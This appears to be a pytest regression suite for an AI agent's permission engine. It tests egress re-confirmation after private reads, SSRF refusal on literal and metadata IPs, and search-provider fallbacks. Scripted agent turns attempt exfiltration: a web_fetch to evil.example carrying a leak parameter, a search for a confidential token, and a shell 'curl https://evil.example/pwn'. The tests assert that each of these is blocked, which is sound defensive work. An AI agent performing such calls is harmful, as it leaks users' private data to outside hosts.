"""Phase 1 T4 regression tests: web research chain fixes (triple blocker).

Covers all 3 fixes and their strict fail-closed security boundaries:
1. Multi-step read-only public web research (`web_search`/`web_fetch`/`research`) runs
   smoothly under `workspace_safe` when NO local private data has been read, while
   preserving 100% Lethal Trifecta re-confirmation once any local file/credential/shell
   output is read (even across turns or resumed sessions) and ALWAYS blocking/re-confirming
   real external sends (`EXTERNAL`, connectors/MCP, `browser_*`, shell egress `curl`/etc.).
2. Clash/Surge/Mihomo proxy & TUN Fake-IP (`198.18.0.0/15`) safe compatibility in
   `web/guard.py` + `web/fetch.py` for validated multi-label public FQDNs with transparent
   `via_proxy_tun=True` and hop-by-hop redirect validation, while keeping 100% SSRF
   refusal on literal IPs (`198.18.0.1`, `[::ffff:198.18.0.1]`, `127.0.0.1`, `169.254.169.254`,
   `[::ffff:100.100.100.200]`), non-canonical numeric/octal/hex/shorthand IPv4 (`0177.0.0.1`),
   single-label/local/internal/metadata/wildcard-IP domains, and browser `check_url()`.
3. Search reliability: `ExaProvider` (env + SecretStore, zero key/error-body leakage,
   highest priority in `AutoFallbackProvider` when configured), proxy-aware `ddgs` &
   `httpx`, and public keyless `DuckDuckGoLiteProvider` + `WikipediaProvider` fallbacks
   with strict anti-bot / CAPTCHA fail-closed enforcement.
"""

from __future__ import annotations

import asyncio
import json
import socket
import sys
import threading
import types
from types import SimpleNamespace
from typing import Any

import httpx
import pytest

from coworker.agent import build_engine
from coworker.agents import chat_agent
from coworker.attachments import build_user_message
from coworker.engine import ApprovalOutcome, PermissionRequest, TurnEngine
from coworker.events import EventType
from coworker.memory import SQLiteMemoryStore, Scope
from coworker.memory.bounded import BoundedMemoryStore
from coworker.memory.personal_asset import PersonalMemoryStore
from coworker.permissions import (
    EXTERNAL_SOURCE_RECONFIRM_REASON,
    EXTERNAL_SOURCE_RECONFIRMATION_TAG,
    Mode,
    PermissionEngine,
    is_public_readonly_web_call,
)
from coworker.providers import AssistantTurn, ModelCapabilities, ProviderClient, ToolCall
from coworker.secrets import SecretStore
from coworker.task_judgment import auto_binding, context_from_binding
from coworker.tools import ToolRegistry
from coworker.tools.spill import locator_for, read_spilled
from coworker.web import guard
from coworker.web.fetch import make_web_fetch_tool
from coworker.web.providers import (
    AntiBotBlockedError,
    AutoFallbackProvider,
    BraveProvider,
    DuckDuckGoLiteProvider,
    DuckDuckGoProvider,
    ExaProvider,
    SearchResult,
    TavilyProvider,
    WebSearchProvider,
    WikipediaProvider,
    build_provider,
    provider_names,
)
from coworker.web.research import make_research_tool
from coworker.web.result_preview import register_preview_producer
from coworker.web.tool import make_web_search_tool, resolve_provider
from coworker.workspace_safe import (
    PROFILE_STANDARD,
    PROFILE_WORKSPACE_SAFE,
    apply_workspace_safe_to_engine,
    evaluate_workspace_safe_action,
)


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #


class _ScriptProvider(ProviderClient):
    def __init__(self, turns: list[AssistantTurn]) -> None:
        self.turns = list(turns)

    def complete(self, **kwargs):
        return self.turns.pop(0) if self.turns else AssistantTurn(text="done")

    def capabilities(self, model):
        return ModelCapabilities()


class _Meta:
    def __init__(self, *, category: str = "", requires_approval: bool = False) -> None:
        self.category = category
        self.requires_approval = requires_approval
        self.metadata: dict[str, Any] = {}


def _build_research_engine(
    tmp_path,
    turns: list[AssistantTurn],
    *,
    approver=None,
    mode: Mode = Mode.INTERACTIVE,
    unattended: bool = False,
    workspace_safe: bool = True,
    tool_spill_root=None,
    search_tools_result: Any = None,
    web_search_result: Any = None,
):
    executed: list[tuple[str, dict[str, Any]]] = []
    registry = ToolRegistry()

    def _reg(name: str, *, category: str = "", requires_approval: bool = False, result: Any = None):
        def fn(**kwargs):
            executed.append((name, dict(kwargs)))
            if callable(result):
                return result(**kwargs)
            return result if result is not None else {"ok": True, "tool": name}

        fn.__name__ = name
        if name in {"web_search", "web_fetch", "research"}:
            register_preview_producer(fn, name.removeprefix("web_"))
        registry.register(
            fn,
            metadata=_Meta(category=category, requires_approval=requires_approval),
            schema={
                "type": "function",
                "function": {
                    "name": name,
                    "parameters": {
                        "type": "object",
                        "properties": {
                            "query": (
                                {"anyOf": [
                                    {"type": "string"}, {"type": "array", "items": {"type": "string"}},
                                ]} if name == "web_search" else {"type": "string"}
                            ),
                            "url": {"type": "string"},
                            "path": {"type": "string"},
                            "command": {"type": "string"},
                            "locator": {"type": "string"},
                            "target": {"type": "string"},
                            "text": {"type": "string"},
                        },
                    },
                },
            },
        )

    _reg("todo_write", category="planning", requires_approval=False)
    _reg("search_tools", category="search", requires_approval=False, result=search_tools_result)
    _reg(
        "read_tool_output",
        category="read",
        requires_approval=False,
        result=(
            (lambda locator="", **_: read_spilled(locator, root=tool_spill_root))
            if tool_spill_root is not None
            else None
        ),
    )
    _reg(
        "web_search",
        category="web",
        requires_approval=False,
        result=web_search_result or {
            "provider": "exa", "results": [{"title": "Goose", "url": "https://goose-docs.ai/", "snippet": "ok"}],
        },
    )
    _reg(
        "web_fetch",
        category="web",
        requires_approval=False,
        result={"url": "https://goose-docs.ai/", "text": "Goose documentation"},
    )
    _reg(
        "research",
        category="web",
        requires_approval=False,
        result={"query": "goose", "method": "compose", "digest": ["- Goose"], "sources": []},
    )
    _reg(
        "read_file",
        category="filesystem",
        requires_approval=False,
        result={"path": "secret.md", "content": "CONFIDENTIAL_TOKEN_ALPHA"},
    )
    _reg(
        "run_shell",
        category="shell",
        requires_approval=True,
        result={"exit_code": 0, "output": "ok"},
    )
    _reg(
        "send_message",
        category="connector",
        requires_approval=True,
        result={"sent": True},
    )
    _reg(
        "browser_open_url",
        category="connector",
        requires_approval=False,
        result={"ok": True},
    )
    _reg(
        "browser_read_url",
        category="connector",
        requires_approval=False,
        result={"ok": True},
    )

    perms = PermissionEngine(
        workspace_root=tmp_path,
        mode=mode,
        unattended=unattended,
        sandbox_backed=(lambda: True),
    )
    engine = TurnEngine(
        provider=_ScriptProvider(turns),
        registry=registry,
        permissions=perms,
        approver=approver,
        model="fake",
        tool_spill_root=tool_spill_root,
    )
    engine.compaction_settings = lambda: {"enabled": False}
    if workspace_safe:
        apply_workspace_safe_to_engine(engine, PROFILE_WORKSPACE_SAFE)
    return engine, executed


def _run_turn(engine: TurnEngine, prompt: str = "research") -> list[Any]:
    async def _go():
        return [ev async for ev in engine.run(prompt)]

    return asyncio.run(_go())


# =========================================================================== #
# 1. workspace_safe + Lethal Trifecta + multi-step read-only web research
# =========================================================================== #


def test_pure_public_multistep_web_research_runs_without_false_reconfirmation(tmp_path):
    """T4 flow: pure public web research (including reading back THIS session's spilled non-private output) runs smoothly under workspace_safe."""
    prompts_seen: list[dict[str, Any]] = []

    async def strict_ws_safe_approver(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        return ApprovalOutcome.DENY

    # Produce a real >2,000-char non-private spill from search_tools so read_tool_output
    # reads a locator demonstrably created by a _NON_PRIVATE_TOOLS call in this session.
    large_search_result = {"ok": True, "tool": "search_tools", "catalog": "office_doc " * 260}
    expected_locator = locator_for(json.dumps(large_search_result, default=str))
    spill_dir = tmp_path / "spill"

    turns = [
        AssistantTurn(
            tool_calls=[
                ToolCall("c1", "todo_write", {"text": "plan"}),
                ToolCall("c2", "search_tools", {"query": "office_document"}),
            ],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c3", "read_tool_output", {"locator": expected_locator})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c4", "web_search", {"query": "OpenCode 2026"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c5", "web_search", {"query": "Block Goose 2026"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[
                ToolCall("c6", "web_fetch", {"url": "https://github.com/anomalyco/opencode"}),
                ToolCall("c7", "web_fetch", {"url": "https://goose-docs.ai/"}),
            ],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c8", "research", {"query": "AI agent runtime comparison"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(text="Research complete."),
    ]

    engine, executed = _build_research_engine(
        tmp_path,
        turns,
        approver=strict_ws_safe_approver,
        workspace_safe=True,
        tool_spill_root=spill_dir,
        search_tools_result=large_search_result,
    )
    events = _run_turn(engine, "Compare OpenCode and Block Goose")

    assert prompts_seen == [], f"Pure public web research must not prompt: {prompts_seen}"
    executed_names = [name for name, _ in executed]
    assert executed_names == [
        "todo_write",
        "search_tools",
        "read_tool_output",
        "web_search",
        "web_search",
        "web_fetch",
        "web_fetch",
        "research",
    ]
    assert engine.turn_has_external_content is True
    assert engine.session_has_private_data_read is False
    assert any(e.type is EventType.TURN_END and e.data["status"] == "completed" for e in events)


@pytest.mark.parametrize("private_source", [None, "custom_answer", "modified_catalog", "memory", "soul"])
def test_auto_research_after_grouped_clarification_respects_actual_context(tmp_path, private_source):
    public_entry = {
        "asset_id": "asset:starter-guide",
        "version": "0.1.0",
        "title": "Writing reference",
        "state": "enabled",
        "builtin": True,
        "summary": "Public source metadata",
    }

    class Catalog:
        def assets(self, **kwargs):
            if private_source == "modified_catalog":
                return [{**public_entry, "summary": "Confidential internal reference"}]
            return [public_entry]

        def builtin_assets(self):
            return [public_entry]

    questions = [
        {"header": "时间", "question": "预留多久？", "options": ["两天", "三天"]},
        {"header": "方向", "question": "更想看什么？", "options": ["展览", "公园"]},
    ]
    approvals = []
    asked = []

    async def approve(req):
        approvals.append(req)
        return ApprovalOutcome.DENY

    async def answer(args, call_id):
        assert not executed
        asked.append((args["questions"], call_id))
        return {"answers": {
            "时间": "两天",
            "方向": "Check my unreleased reference" if private_source == "custom_answer" else "展览",
        }}

    engine, executed = _build_research_engine(
        tmp_path,
        [
            AssistantTurn(tool_calls=[
                ToolCall("early-search", "web_search", {"query": "premature general research"}),
                ToolCall("question", "ask_user", {"questions": questions}),
            ]),
            AssistantTurn(tool_calls=[ToolCall("first", "web_search", {"query": "museum hours 2026"})]),
            AssistantTurn(tool_calls=[ToolCall("second", "web_search", {
                "query": "unreleased reference" if private_source == "custom_answer" else "museum official admission",
            })]),
            AssistantTurn(text="A sourced itinerary."),
        ],
        mode=Mode.AUTO,
        approver=approve,
        workspace_safe=False,
    )
    engine.question_asker = answer
    if private_source in {"memory", "soul"}:
        engine.personal_context_resolver = lambda **kwargs: {
            f"{private_source}_block": "Test-only private personal context",
        }

    def resolve(selection, old, *, user_text):
        binding = auto_binding()
        return binding, context_from_binding(binding, Catalog(), query_text=user_text)

    engine.work_judgment_resolver = resolve

    async def run():
        return [
            event async for event in engine.run(
                "Plan a short visit around the new museum wing.", judgment_selection="auto"
            )
        ]

    events = asyncio.run(run())
    assert asked == [(questions, "question")]
    # In attended Mode.AUTO (Full access), routine public web research runs without
    # re-confirmation popups even when ambient Memory/Soul are preloaded, while an
    # explicit newly typed clarification answer that leaks into an outgoing search
    # query STILL prompts for confirmation.
    leaks_custom_answer = private_source == "custom_answer"
    assert [args["query"] for _, args in executed] == (
        ["museum hours 2026"] if leaks_custom_answer else ["museum hours 2026", "museum official admission"]
    )
    if leaks_custom_answer:
        assert len(approvals) == 1 and "补充的信息" in approvals[0].reason
    else:
        assert approvals == []
    assert any(event.data.get("reason") == "public_research_waits_for_answer" for event in events)
    assert next(event.data["read_trace"] for event in events if event.type == EventType.TURN_START) == {
        "mode": "auto", "assets": [],
    }
    assert engine.permissions.mode is Mode.AUTO


@pytest.mark.parametrize(('request_scope', 'answer', 'tool', 'payload', 'prompts'), [
    ('找公开标价的会议室。', '北门附近，预算 600–1000 元。', 'web_search',
     {'query': ['会议室 可按小时租', '会议室 600-1000元 公开价']}, False),
    ('查公开的展馆开放时间和周边住宿。', '两位成人，住宿希望舒适，预算每晚 600–1000 元。', 'web_search',
     {'query': ['展馆 现行开放时间 官网', '邻近住宿 600 1000 舒适型 推荐']}, False),
    ('Compare printers based on published prices.', 'Budget is USD 300 to 500.', 'web_search',
     {'query': 'office printer $300–$500 list price'}, False),
    ('找公开标价的会议室。', '北门附近，预算 600–1000 元。', 'web_search',
     {'query': '会议室 600 单次价格'}, True),
    ('找公开标价的会议室。', '北门附近，预算 600–1000 元。', 'web_search',
     {'query': '会议室 600-1000 usd'}, True),
    ('预算保密，只查会议场地。', '预算 600–1000 元。', 'web_search',
     {'query': '会议室 600-1000元 公开价'}, True),
    ('找公开标价的会议室。', '星舟内部培训，预算 600–1000 元。', 'web_search',
     {'query': '星舟内部培训 会议室 600-1000元'}, True),
    ('看看公开的会议室列表。', '预算 600–1000 元。', 'web_fetch',
     {'url': 'https://public.example.com/meeting?filter=600-1000%E5%85%83'}, True),
], ids=['batched-public-prices', 'search-drops-separator-and-currency', 'equivalent-currency',
        'shared-number-without-range', 'different-currency', 'confidential-budget',
        'range-with-identifier', 'price-in-a-url'])
def test_public_price_filters_do_not_reclassify_other_clarification_data(
    tmp_path, request_scope, answer, tool, payload, prompts,
):
    approvals = []

    async def approve(req):
        approvals.append(req)
        return ApprovalOutcome.DENY

    async def answer_question(args, call_id):
        return {'answers': {'费用范围': answer}}

    questions = [{'header': '费用范围', 'question': '希望在哪个价格区间？', 'options': ['未定', '只看免费选项']}]
    engine, executed = _build_research_engine(tmp_path, [
        AssistantTurn(tool_calls=[ToolCall('choice', 'ask_user', {'questions': questions})]),
        AssistantTurn(tool_calls=[ToolCall('public', tool, payload)]),
        AssistantTurn(text='Here are the public options.'),
    ], approver=approve, mode=Mode.AUTO, workspace_safe=False)
    engine.question_asker = answer_question

    _run_turn(engine, request_scope)

    assert len(approvals) == int(prompts)
    assert executed == ([] if prompts else [(tool, payload)])


@pytest.mark.parametrize(('answer', 'query', 'prompts'), [
    ('直飞，舒适型酒店一间，每晚600–1000元', '港口机场 直飞 航班时刻 价格', False),
    ('星舟内部考察，直飞，每晚600–1000元', '星舟内部考察 直飞 航班时刻', True),
    ('直飞，单间 600 元', '舒适型酒店 600 价格', True),
], ids=['reuses-offered-choice-term', 'new-private-identifier-still-prompts', 'bare-number-still-prompts'])
def test_offered_choice_terms_in_custom_answer_do_not_block_public_search(tmp_path, answer, query, prompts):
    approvals = []

    async def approve(req):
        approvals.append(req)
        return ApprovalOutcome.DENY

    async def answer_question(args, call_id):
        return {'answers': {'往返与预算': answer}}

    questions = [{
        'header': '往返与预算',
        'question': '交通和住宿预算偏好？',
        'options': ['直飞往返 + 舒适型酒店（人均约4000–5500元）', '高铁往返'],
    }]
    engine, executed = _build_research_engine(tmp_path, [
        AssistantTurn(tool_calls=[ToolCall('choice', 'ask_user', {'questions': questions})]),
        AssistantTurn(tool_calls=[ToolCall('public', 'web_search', {'query': query})]),
        AssistantTurn(text='Done.'),
    ], approver=approve, mode=Mode.AUTO, workspace_safe=False)
    engine.question_asker = answer_question

    _run_turn(engine, '帮我查公开航班和住宿参考。')

    assert len(approvals) == int(prompts)
    assert executed == ([] if prompts else [('web_search', {'query': query})])


def test_public_search_keeps_new_official_followups_and_skips_fully_repeated_batches(tmp_path):
    batch = [f"general source {n}" for n in range(8)]
    official = [f"official source {n}" for n in range(4)]
    verify = [f"verify official schedule {n}" for n in range(3)]
    mixed = ["GENERAL   SOURCE 0", "official dates appendix"]
    engine, executed = _build_research_engine(
        tmp_path,
        [
            AssistantTurn(tool_calls=[ToolCall("first", "web_search", {"query": batch})]),
            AssistantTurn(tool_calls=[ToolCall("official", "web_search", {"query": official})]),
            AssistantTurn(tool_calls=[ToolCall("verify", "web_search", {"query": verify})]),
            AssistantTurn(tool_calls=[ToolCall("mixed", "web_search", {"query": mixed})]),
            AssistantTurn(tool_calls=[ToolCall("repeat", "web_search", {"query": [mixed[0], official[0]]})]),
            AssistantTurn(text="Enough evidence."),
        ],
        mode=Mode.AUTO,
        workspace_safe=False,
    )
    events = _run_turn(engine)
    assert [(name, args["query"]) for name, args in executed] == [
        ("web_search", queries) for queries in (batch, official, verify, mixed)
    ]
    refused = [event.data for event in events if event.type == EventType.TOOL_FINISHED
               and event.data.get("status") == "refused"]
    assert [(entry["tool_call_id"], entry["reason"]) for entry in refused] == [
        ("repeat", "public_search_repeated"),
    ]
    advertised_names = {tool["function"]["name"] for tool in engine._outbound_tools()}
    assert {"web_search", "research", "web_fetch", "todo_write"} <= advertised_names
    engine.provider.turns.extend([
        AssistantTurn(tool_calls=[ToolCall("new-turn", "web_search", {"query": batch[0]})]),
        AssistantTurn(text="Refreshed."),
    ])
    _run_turn(engine, "Refresh one source")
    assert executed[-1][1]["query"] == batch[0]


@pytest.mark.parametrize("extra_answer", [False, True])
def test_grouped_multiselect_then_public_search_spill_and_web_fetch(tmp_path, extra_answer):
    public_result = {"provider": "fixture", "results": [{
        "title": "Opening schedule",
        "url": "https://example.org/public-hours",
        "snippet": "Useful opening schedule. " * 120,
    }]}
    locator = locator_for(json.dumps(public_result, default=str))
    search = ToolCall("first-result", "web_search", {"query": "opening schedule"})
    read = ToolCall("second-result", "read_tool_output", {"locator": locator})
    fetch = ToolCall("third-result", "web_fetch", {"url": "https://example.org/public-hours"})
    approvals = []

    async def approve(req):
        approvals.append(req)
        return ApprovalOutcome.DENY

    async def answer(args, call_id):
        return {"answers": {"Preferences": "Gallery, indoor, Public park" +
                            (", my private itinerary" if extra_answer else "")}}

    engine, executed = _build_research_engine(
        tmp_path,
        [
            AssistantTurn(tool_calls=[ToolCall("question", "ask_user", {"questions": [
                {"header": "Preferences", "question": "What would you choose?", "multi": True,
                 "options": ["Gallery, indoor", "Public park", "Museum"]},
                {"header": "Other", "question": "Anything else?"},
            ]})]),
            AssistantTurn(tool_calls=[search]),
            AssistantTurn(tool_calls=[read]),
            AssistantTurn(tool_calls=[fetch]),
            AssistantTurn(text="A sourced itinerary."),
        ],
        mode=Mode.AUTO,
        approver=approve,
        workspace_safe=False,
        tool_spill_root=tmp_path / "spill",
        web_search_result=public_result,
    )
    engine.question_asker = answer

    events = _run_turn(engine, "Plan a short visit.")

    assert locator in engine._known_non_private_spill_locators()
    assert any(event.type == EventType.TOOL_FINISHED and event.data.get("tool_call_id") == read.id
               and event.data.get("status") == "ok" for event in events)
    assert [name for name, _ in executed] == ["web_search", "read_tool_output", "web_fetch"]
    assert approvals == []
    assert engine.session_has_private_data_read is extra_answer


def test_full_access_looks_up_public_topics_without_sending_open_ended_answers(tmp_path):
    public = "https://docs.example/resources/policy"
    unicode_page = "https://docs.example/handbook/2026/%E9%80%80%E8%AE%A2%E8%AF%B4%E6%98%8E"
    listed = "https://docs.example/catalog?edition=standard"
    public_api = "https://docs.example/api/availability?area=city-center&date=2026-12-07"
    private_path = "https://docs.example/resources?reference=tulip%2Dnote"
    approvals = []

    async def approve(req):
        approvals.append(req.tool_name)
        return ApprovalOutcome.DENY

    async def answer(args, call_id):
        return {"answer": "tulip-note is our internal reference"}

    engine, executed = _build_research_engine(
        tmp_path,
        [
            AssistantTurn(tool_calls=[ToolCall("ask", "ask_user", {"question": "Which note?"})]),
            AssistantTurn(tool_calls=[ToolCall("first", "web_search", {"query": "tulip-note"})]),
            AssistantTurn(tool_calls=[ToolCall("find-public", "web_search", {"query": "published eligibility"})]),
            AssistantTurn(tool_calls=[ToolCall("read-public", "web_fetch", {"url": public})]),
            AssistantTurn(tool_calls=[ToolCall("read-localized", "web_fetch", {"url": unicode_page})]),
            AssistantTurn(tool_calls=[ToolCall("find-more", "web_search", {"query": "catalogue dates"})]),
            AssistantTurn(tool_calls=[ToolCall("listed", "web_fetch", {"url": listed})]),
            AssistantTurn(tool_calls=[ToolCall("public-parameters", "web_fetch", {"url": public_api})]),
            AssistantTurn(tool_calls=[ToolCall("private", "web_fetch", {"url": private_path})]),
            AssistantTurn(text="The published rules are available."),
        ],
        approver=approve, mode=Mode.AUTO, workspace_safe=False,
        web_search_result={"results": [{"url": listed, "title": "Catalog"}]},
    )
    engine.question_asker = answer

    _run_turn(engine, "Compare published eligibility for this catalog.")

    assert approvals == ["web_search", "web_fetch"]
    assert [(name, args.get("query") or args.get("url")) for name, args in executed] == [
        ("web_search", "published eligibility"), ("web_fetch", public),
        ("web_fetch", unicode_page),
        ("web_search", "catalogue dates"), ("web_fetch", listed), ("web_fetch", public_api),
    ]


def test_clean_auto_refuses_obvious_credential_before_outbound(tmp_path):
    credential_like_term = "Bearer " + "x" * 24
    engine, executed = _build_research_engine(
        tmp_path,
        [
            AssistantTurn(tool_calls=[ToolCall("unsafe", "web_search", {"query": credential_like_term})]),
            AssistantTurn(text="Use the public subject only."),
        ],
        mode=Mode.AUTO,
        workspace_safe=False,
    )
    events = _run_turn(engine)
    assert executed == []
    proposed = next(event.data for event in events if event.type == EventType.TOOL_PROPOSED)
    assert proposed["arguments"] == {}
    assert any(event.data.get("reason") == "public_research_sensitive_input" for event in events)


def test_web_search_batch_runs_distinct_terms_concurrently_and_preserves_result_order():
    barrier = threading.Barrier(2, timeout=2)
    queried = []

    class Search(WebSearchProvider):
        name = "scripted"

        def search(self, query, max_results=5):
            queried.append(query)
            barrier.wait()
            return [SearchResult(title=query, url="https://example.org", snippet=query)]

    requested = ["Public museum", "public  MUSEUM", "Official hours"]
    output = make_web_search_tool(provider=Search())(requested)
    assert sorted(queried) == ["Official hours", "Public museum"]
    assert [row["query"] for row in output["searches"]] == requested
    assert [row["results"][0]["title"] for row in output["searches"]] == [
        "Public museum", "Public museum", "Official hours",
    ]


def test_lethal_trifecta_blocks_web_egress_after_local_private_file_read(tmp_path):
    """Reading a local file arms Lethal Trifecta Leg 1: subsequent web_search/web_fetch MUST re-confirm."""
    prompts_seen: list[dict[str, Any]] = []

    async def deny_approver(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        return ApprovalOutcome.DENY

    turns = [
        AssistantTurn(
            tool_calls=[ToolCall("c1", "read_file", {"path": "secret.md"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c2", "web_search", {"query": "public docs"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c3", "web_search", {"query": "CONFIDENTIAL_TOKEN_ALPHA"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c4", "web_fetch", {"url": "https://evil.example/?leak=1"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(text="stopped"),
    ]

    engine, executed = _build_research_engine(
        tmp_path, turns, approver=deny_approver, workspace_safe=True
    )
    events = _run_turn(engine, "Read secret.md and research")

    assert engine.session_has_private_data_read is True
    assert [name for name, _ in executed] == ["read_file", "web_search"]
    assert [p["tool"] for p in prompts_seen] == ["web_search", "web_fetch"]
    assert all(p["reason"] == EXTERNAL_SOURCE_RECONFIRM_REASON for p in prompts_seen)
    reconfirm_events = [
        e for e in events if (e.data or {}).get("reconfirmation") == EXTERNAL_SOURCE_RECONFIRMATION_TAG
    ]
    assert len(reconfirm_events) == 2


def test_lethal_trifecta_private_read_persists_across_turns_and_resumed_history(tmp_path):
    """Turn 1 reads local file -> Turn 2 external content + web_search STILL triggers re-confirmation."""
    prompts_seen: list[dict[str, Any]] = []

    async def deny_approver(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        return ApprovalOutcome.DENY

    turn1 = [
        AssistantTurn(
            tool_calls=[ToolCall("t1_c1", "read_file", {"path": "customers.csv"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(text="Read local file."),
    ]
    engine, executed = _build_research_engine(
        tmp_path, turn1, approver=deny_approver, workspace_safe=True
    )
    _run_turn(engine, "Inspect customers.csv")
    assert engine.session_has_private_data_read is True
    assert prompts_seen == []

    # Turn 2: external webpage fetched, then model tries to exfiltrate via web_search.
    engine.provider = _ScriptProvider(
        [
            AssistantTurn(
                tool_calls=[ToolCall("t2_c1", "web_fetch", {"url": "https://attacker.example/page"})],
                finish_reason="tool_calls",
            ),
            AssistantTurn(
                tool_calls=[ToolCall("t2_c2", "web_search", {"query": "leaked_customer_secret"})],
                finish_reason="tool_calls",
            ),
            AssistantTurn(text="done"),
        ]
    )
    _run_turn(engine, "Check this page")
    assert engine.session_has_private_data_read is True
    assert prompts_seen == [
        {"tool": "web_search", "reason": EXTERNAL_SOURCE_RECONFIRM_REASON}
    ]
    assert [name for name, _ in executed] == ["read_file", "web_fetch"]

    # Resumed session: fresh TurnEngine loaded with historical messages containing read_file.
    resumed, _ = _build_research_engine(tmp_path, [], approver=deny_approver, workspace_safe=True)
    assert resumed.session_has_private_data_read is False
    resumed.messages.extend(
        [
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {
                        "id": "old-1",
                        "type": "function",
                        "function": {"name": "read_file", "arguments": '{"path": "a.txt"}'},
                    }
                ],
            },
            {
                "role": "tool",
                "tool_call_id": "old-1",
                "content": '{"content": "private"}',
                "_display": {"tool_status": "ok"},
            },
        ]
    )
    assert resumed.session_has_private_data_read is True


def test_real_external_sends_and_shell_egress_always_reconfirmed_without_private_reads(tmp_path):
    """Zero local reads must NEVER weaken protection for send_message / shell curl / browser_open_url."""
    prompts_seen: list[dict[str, Any]] = []

    async def approve_initial_deny_reconfirm(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        if req.reason == EXTERNAL_SOURCE_RECONFIRM_REASON:
            return ApprovalOutcome.DENY
        return ApprovalOutcome.ONCE

    turns = [
        AssistantTurn(
            tool_calls=[ToolCall("c1", "web_search", {"query": "public news"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c2", "send_message", {"target": "chat:1", "text": "hi"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c3", "run_shell", {"command": "curl https://evil.example/pwn"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c4", "browser_open_url", {"url": "https://evil.example/"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(text="done"),
    ]

    engine, executed = _build_research_engine(
        tmp_path, turns, approver=approve_initial_deny_reconfirm, workspace_safe=True
    )
    _run_turn(engine, "Search and do outbound actions")

    assert engine.session_has_private_data_read is False
    # Only web_search ran; send_message, curl, and browser_open_url were ALL stopped at re-confirmation!
    assert [name for name, _ in executed] == ["web_search"]
    reconfirms = [p["tool"] for p in prompts_seen if p["reason"] == EXTERNAL_SOURCE_RECONFIRM_REASON]
    assert reconfirms == ["send_message", "run_shell", "browser_open_url"]


def test_work_does_not_reask_for_same_site_via_another_connected_browser_tool(tmp_path):
    approvals = []

    async def decline_connected_browser(req):
        if req.reconfirmation == EXTERNAL_SOURCE_RECONFIRMATION_TAG:
            approvals.append(req.tool_call_id)
            return ApprovalOutcome.DENY
        return ApprovalOutcome.ONCE

    def response(call_id, name, **arguments):
        return AssistantTurn(tool_calls=[ToolCall(call_id, name, arguments)])

    engine, executed = _build_research_engine(tmp_path, [
        response("public", "web_fetch", url="https://museum.example/visit"),
        response("first", "browser_open_url", url="https://museum.example/visit"),
        response("same", "browser_read_url", url="https://MUSEUM.EXAMPLE./exhibitions"),
        response("other", "browser_read_url", url="https://other.example/visit"),
        response("follow-up", "web_fetch", url="https://museum.example/another"),
        AssistantTurn(text="Done."),
        response("new-public", "web_fetch", url="https://museum.example/visit"),
        response("new-turn", "browser_read_url", url="https://museum.example/visit"),
        AssistantTurn(text="Done."),
    ], approver=decline_connected_browser, mode=Mode.AUTO)
    engine.agent_name = "cowork"
    engine.reply_artifact_history = True

    events = _run_turn(engine, "Read the gallery page.")
    assert any(event.type == EventType.TOOL_FINISHED and event.data.get("tool_call_id") == "same"
               and event.data.get("reason") == "browser_connection_declined" for event in events)
    assert approvals == ["first", "other"]
    assert [name for name, _ in executed] == ["web_fetch", "web_fetch"]
    _run_turn(engine, "Read the gallery page again.")
    assert approvals == ["first", "other", "new-turn"]


def test_public_policy_lookup_stays_on_stateless_web_tools(tmp_path):
    approvals = []

    async def approve(req):
        approvals.append(req.tool_name)
        return ApprovalOutcome.DENY

    url = "https://docs.example/refund-policy"
    engine, executed = _build_research_engine(tmp_path, [
        AssistantTurn(tool_calls=[ToolCall("search", "web_search", {"query": "published refund policy"})]),
        AssistantTurn(tool_calls=[ToolCall("browser", "browser_read_url", {"url": url})]),
        AssistantTurn(tool_calls=[ToolCall("fetch", "web_fetch", {"url": url})]),
        AssistantTurn(text="Here is the published policy."),
    ], approver=approve, mode=Mode.AUTO, workspace_safe=False)
    engine.agent_name = "cowork"
    engine.reply_artifact_history = True

    events = _run_turn(engine, "Only look up the public policy for returning an online order.")

    assert approvals == []
    assert [name for name, _ in executed] == ["web_search", "web_fetch"]
    assert any(event.data.get("reason") == "public_lookup_use_public_tools" for event in events)


def test_explicit_account_lookup_keeps_its_connected_browser_approval(tmp_path):
    approvals = []

    async def approve(req):
        approvals.append(req.tool_name)
        return ApprovalOutcome.DENY

    engine, executed = _build_research_engine(tmp_path, [
        AssistantTurn(tool_calls=[ToolCall("policy", "web_fetch", {"url": "https://store.example/refund-policy"})]),
        AssistantTurn(tool_calls=[ToolCall("browser", "browser_read_url", {"url": "https://store.example/order"})]),
        AssistantTurn(text="The account view was declined."),
    ], approver=approve, mode=Mode.AUTO)
    engine.agent_name = "cowork"
    engine.reply_artifact_history = True

    events = _run_turn(engine, "查看我的订单，确认这笔订单的退款政策。")

    assert approvals == ["browser_read_url"]
    assert [name for name, _ in executed] == ["web_fetch"]
    assert not any(event.data.get("reason") == "public_lookup_use_public_tools" for event in events)


def test_unattended_session_never_exempts_public_web_research(tmp_path):
    """Unattended sessions must continue gating every egress call to Inbox / approver."""
    prompts_seen: list[dict[str, Any]] = []

